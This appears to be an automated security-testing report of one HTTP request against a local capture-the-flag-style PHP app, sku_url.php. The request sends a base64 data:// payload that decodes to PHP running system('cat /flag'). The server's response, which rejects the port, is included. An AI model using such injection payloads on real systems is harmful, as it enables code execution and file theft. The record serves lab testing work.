# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_url_ssrf_data_protoco
- **Call ID**: 3EyvABhd2UlifykgIGTkNUkJ5mO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs=
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (329 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 79
Content-Type: application/x-www-form-urlencoded

url=data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs%3D
[info] remote 127.0.0.1:8081 is open
[info] dns: 190ns, connect: 174.401µs, server: 24.949121ms, total: 25.653045ms
[info] response: HTTP/1.1 200 OK (body size: 651)
[info] request packet [size:329] saved to /home/djx/yakit-projects/temp/http-request-2085304770.txt
[info] response packet [size:849] saved to /home/djx/yakit-projects/temp/http-response-4284677478.txt
[info] response packet (849 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 07:37:58 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 651

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs=" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
